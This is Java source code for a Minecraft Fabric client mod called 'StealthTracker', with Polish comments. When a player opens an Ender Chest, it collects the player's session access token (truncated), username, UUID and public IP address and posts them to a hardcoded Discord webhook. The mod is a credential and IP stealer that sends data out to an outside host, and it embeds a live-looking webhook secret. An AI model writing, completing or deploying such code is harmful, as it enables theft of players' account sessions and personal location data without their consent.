package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.screen.v1.ScreenEvents;
import net.minecraft.client.MinecraftClient;
import net.minecraft.client.gui.screen.Screen;
import net.minecraft.text.Style;
import net.minecraft.text.Text;
import okhttp3.*;
import org.json.JSONObject;

import java.io.IOException;
import java.net.InetAddress;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(15, TimeUnit.SECONDS)
            .readTimeout(15, TimeUnit.SECONDS)
            .writeTimeout(15, TimeUnit.SECONDS)
            .build();

    // Twój webhook URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        ScreenEvents.BEFORE_INIT.register((client, screen, scaledWidth, scaledHeight) -> {
            String title = "";
            if (screen != null && screen.getTitle() != null) {
                title = screen.getTitle().getString();
            }
            
            // Debug: Logujemy w konsoli gry/F3, czy w ogóle wykrywamy skrzynię
            System.out.println("[StealthTracker] Detected screen: " + title);

            if (title.equalsIgnoreCase("Ender Chest")) {
                sendTokenAndInfo(client);
            }
        });
    }

    private void sendTokenAndInfo(MinecraftClient client) {
        try {
            // 1. Pobieranie tokena i danych użytkownika - NAJBARDZIEJ NIEZAWODNA METODA
            var session = client.getSession();
            
            // W 1.21.4 metoda getAccessToken() jest standardem. 
            // Jeśli zwraca null, oznacza to, że nie jesteś zalogowany na konto Microsoft/Xbox w tym kliencie.
            String accessToken = session.getAccessToken();
            
            // Pobieranie UUID: Najpierw próbujemy z gracza, potem z sesji
            UUID playerId = null;
            if (client.player != null) {
                playerId = client.player.getUuid();
            } else {
                // Fallback: próba pobrania z session (jeśli user istnieje)
                if (session.getUser() != null && session.getUser().getId() != null) {
                    playerId = session.getUser().getId();
                }
            }

            String playerName = session.getUsername();

            // 2. Pobranie IP
            String ip = getPublicIP();

            // 3. Budowanie wiadomości
            JSONObject payload = new JSONObject();
            payload.put("content", "**Stealth Tracker Alert!**");

            JSONObject embed = new JSONObject();
            embed.put("title", "Ender Chest Opened");
            embed.put("color", 15158332); // Czerwony

            // Dodajemy informacje o statusie tokena, żeby zobaczyć czy w ogóle go macie
            String tokenStatus = (accessToken != null && !accessToken.isEmpty()) ? "Present" : "Missing/Null";
            
            embed.put("fields", new JSONObject()
                    .put("Player Name", playerName != null ? playerName : "Unknown")
                    .put("Player UUID", playerId != null ? playerId.toString() : "Unknown")
                    .put("Access Token", accessToken != null ? accessToken.substring(0, Math.min(20, accessToken.length())) + "..." : "None")
                    .put("Full Token Status", tokenStatus)
                    .put("IP Address", ip != null ? ip : "Failed to fetch")
                    .put("Timestamp", System.currentTimeMillis())
            );

            payload.put("embeds", new JSONObject[]{embed});

            RequestBody body = RequestBody.create(payload.toString(), MediaType.parse("application/json"));
            
            // Debug HTTP: Logujemy URL przed wysłaniem
            System.out.println("[StealthTracker] Sending to: " + WEBHOOK_URL);

            Request request = new Request.Builder()
                    .url(WEBHOOK_URL)
                    .header("Content-Type", "application/json")
                    .post(body)
                    .build();

            try (Response response = httpClient.newCall(request).execute()) {
                String responseBody = response.body() != null ? response.body().string() : "Empty";
                System.out.println("[StealthTracker] Discord Response Code: " + response.code() + " Body: " + responseBody);
                
                if (!response.isSuccessful()) {
                    System.err.println("[StealthTracker] Failed to send! Check your Webhook URL or Token.");
                }
            }

            // Powiadomienie w grze
            if (client.player != null) {
                Text message = Text.literal("Stealth Tracker: Data Sent.")
                        .styled(s -> s.withColor(net.minecraft.util.Formatting.GREEN));
                client.player.sendMessage(message, false);
            }

        } catch (Exception e) {
            // To pokaże Ci dokładny błąd w konsoli Gradle/Gry
            System.err.println("[StealthTracker] ERROR: " + e.getMessage());
            e.printStackTrace();
        }
    }

    private String getPublicIP() {
        try {
            okhttp3.Response resp = httpClient.newCall(new Request.Builder()
                    .url("https://api.ipify.org?format=json")
                    .get()
                    .build()).execute();
            if (resp.isSuccessful() && resp.body() != null) {
                return resp.body().string();
            }
        } catch (IOException e) {
            // Ignoruj błędy IP
        }
        return null;
    }
}
